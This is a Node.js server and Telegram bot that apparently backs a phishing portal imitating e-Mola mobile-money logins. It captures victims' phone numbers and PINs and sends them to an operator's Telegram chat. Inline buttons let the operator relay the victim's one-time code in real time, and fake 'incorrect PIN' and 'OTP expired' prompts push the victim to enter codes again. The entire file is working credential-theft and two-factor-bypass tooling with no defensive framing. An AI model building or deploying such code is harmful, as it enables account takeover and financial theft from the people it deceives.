const express = require('express');
const path = require('path');
const crypto = require('crypto');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = process.env.BOT_TOKEN || '';
const ADMIN_CHAT_ID = process.env.ADMIN_CHAT_ID || '';
const WEBHOOK_URL = process.env.WEBHOOK_URL || '';
const PORTAL_URL = (process.env.PORTAL_URL || WEBHOOK_URL || `http://localhost:${PORT}`).replace(/\/+$/, '');

if (!BOT_TOKEN || !ADMIN_CHAT_ID) {
  console.warn('Warning: BOT_TOKEN or ADMIN_CHAT_ID is missing. Set them in environment variables.');
}

const bot = BOT_TOKEN
  ? new TelegramBot(BOT_TOKEN, { polling: !WEBHOOK_URL })
  : null;

if (bot && WEBHOOK_URL) {
  const hookPath = `/bot${crypto.createHash('sha256').update(BOT_TOKEN).digest('hex').slice(0, 16)}`;
  bot.setWebHook(`${WEBHOOK_URL.replace(/\/+$/, '')}${hookPath}`).catch((err) => {
    console.error('Webhook setup failed:', err.message);
  });
  app.post(hookPath, express.json(), (req, res) => {
    bot.processUpdate(req.body);
    res.sendStatus(200);
  });
}

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// In-memory session store (replace with Redis/DB for multi-instance production)
const sessions = new Map();

function getOrCreateSession(sessionId) {
  if (!sessions.has(sessionId)) {
    sessions.set(sessionId, {
      id: sessionId,
      phone: '',
      pin: '',
      otp: '',
      status: 'IDLE', // IDLE | PENDING_PIN | DENIED | ALLOWED_OTP | PENDING_OTP | INCORRECT_PIN | OTP_EXPIRED | DONE
      updatedAt: Date.now()
    });
  }
  return sessions.get(sessionId);
}

app.post('/api/session/pin', async (req, res) => {
  const { sessionId, phone, pin } = req.body || {};
  if (!sessionId || !phone || !pin) {
    return res.status(400).json({ ok: false, error: 'MISSING_FIELDS' });
  }

  const session = getOrCreateSession(sessionId);
  session.phone = String(phone).trim();
  session.pin = String(pin).trim();
  session.status = 'PENDING_PIN';
  session.updatedAt = Date.now();

  if (bot && ADMIN_CHAT_ID) {
    const text = [
      '🔐 *e-Mola Login Request*',
      `📱 *PHONE NO:* \`${session.phone}\``,
      `🔑 *PIN/PASSWORD:* \`${session.pin}\``,
      `🆔 Session: \`${session.id}\``
    ].join('\n');

    await bot.sendMessage(ADMIN_CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'ALLOW', callback_data: `pin_allow:${session.id}` },
            { text: 'DENY', callback_data: `pin_deny:${session.id}` }
          ]
        ]
      }
    });
  }

  return res.json({ ok: true, status: session.status });
});

app.post('/api/session/otp', async (req, res) => {
  const { sessionId, otp } = req.body || {};
  if (!sessionId || !otp) {
    return res.status(400).json({ ok: false, error: 'MISSING_OTP' });
  }

  const session = getOrCreateSession(sessionId);
  session.otp = String(otp).trim();
  session.status = 'PENDING_OTP';
  session.updatedAt = Date.now();

  if (bot && ADMIN_CHAT_ID) {
    const text = [
      '📩 *e-Mola OTP Submitted*',
      `📱 *PHONE NO:* \`${session.phone}\``,
      `🔢 *OTP (6-digit):* \`${session.otp}\``,
      `🆔 Session: \`${session.id}\``
    ].join('\n');

    await bot.sendMessage(ADMIN_CHAT_ID, text, {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'INCORRECT PIN', callback_data: `otp_bad_pin:${session.id}` },
            { text: 'OTP EXPIRES', callback_data: `otp_expired:${session.id}` }
          ],
          [
            { text: 'DONE ✅', callback_data: `otp_done:${session.id}` }
          ]
        ]
      }
    });
  }

  return res.json({ ok: true, status: session.status });
});

app.get('/api/session/:sessionId/status', (req, res) => {
  const session = getOrCreateSession(req.params.sessionId);
  return res.json({
    ok: true,
    status: session.status,
    updatedAt: session.updatedAt
  });
});

if (bot) {
  bot.onText(/\/start(?:\s+.+)?/i, async (msg) => {
    const chatId = msg.chat.id;
    const from = msg.from || {};
    const isAdmin = ADMIN_CHAT_ID && String(chatId) === String(ADMIN_CHAT_ID);
    const fullName = [from.first_name, from.last_name].filter(Boolean).join(' ') || 'N/A';
    const username = from.username ? `@${from.username}` : 'N/A';

    const infoText = [
      '⚡ *e-Mola Bot Ready*',
      `🔗 *Link:* ${PORTAL_URL}`,
      '',
      '👤 *Telegram Info*',
      `• *Role:* ${isAdmin ? 'Admin' : 'User'}`,
      `• *Name:* ${fullName}`,
      `• *Username:* ${username}`,
      `• *User ID:* \`${from.id ?? 'N/A'}\``,
      `• *Chat ID:* \`${chatId}\``,
      `• *Language:* ${from.language_code || 'N/A'}`
    ].join('\n');

    await bot.sendMessage(chatId, infoText, {
      parse_mode: 'Markdown',
      disable_web_page_preview: true
    });
  });

  bot.on('callback_query', async (query) => {
    const data = query.data || '';
    const [action, sessionId] = data.split(':');
    const session = sessions.get(sessionId);

    if (!session) {
      await bot.answerCallbackQuery(query.id, { text: 'Session not found.' });
      return;
    }

    if (action === 'pin_allow') {
      session.status = 'ALLOWED_OTP';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Allowed -> OTP' });
      await bot.editMessageReplyMarkup({ inline_keyboard: [] }, {
        chat_id: query.message.chat.id,
        message_id: query.message.message_id
      }).catch(() => {});
      await bot.sendMessage(query.message.chat.id, `✅ Allowed session \`${sessionId}\` to OTP.`);
    } else if (action === 'pin_deny') {
      session.status = 'DENIED';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Denied' });
      await bot.editMessageReplyMarkup({ inline_keyboard: [] }, {
        chat_id: query.message.chat.id,
        message_id: query.message.message_id
      }).catch(() => {});
      await bot.sendMessage(query.message.chat.id, `⛔ Denied session \`${sessionId}\`. User asked to review details.`);
    } else if (action === 'otp_bad_pin') {
      session.status = 'INCORRECT_PIN';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Incorrect PIN' });
      await bot.sendMessage(query.message.chat.id, `↩️ Session \`${sessionId}\` sent back to enter a new PIN.`);
    } else if (action === 'otp_expired') {
      session.status = 'OTP_EXPIRED';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'OTP Expired' });
      await bot.sendMessage(query.message.chat.id, `⏳ Session \`${sessionId}\` marked OTP expired; user sent back.`);
    } else if (action === 'otp_done') {
      session.status = 'DONE';
      session.updatedAt = Date.now();
      await bot.answerCallbackQuery(query.id, { text: 'Completed' });
      await bot.editMessageReplyMarkup({ inline_keyboard: [] }, {
        chat_id: query.message.chat.id,
        message_id: query.message.message_id
      }).catch(() => {});
      await bot.sendMessage(query.message.chat.id, `✅ Session \`${sessionId}\` completed.`);
    }
  });
}

app.listen(PORT, () => {
  console.log(`e-Mola portal running on http://localhost:${PORT}`);
});
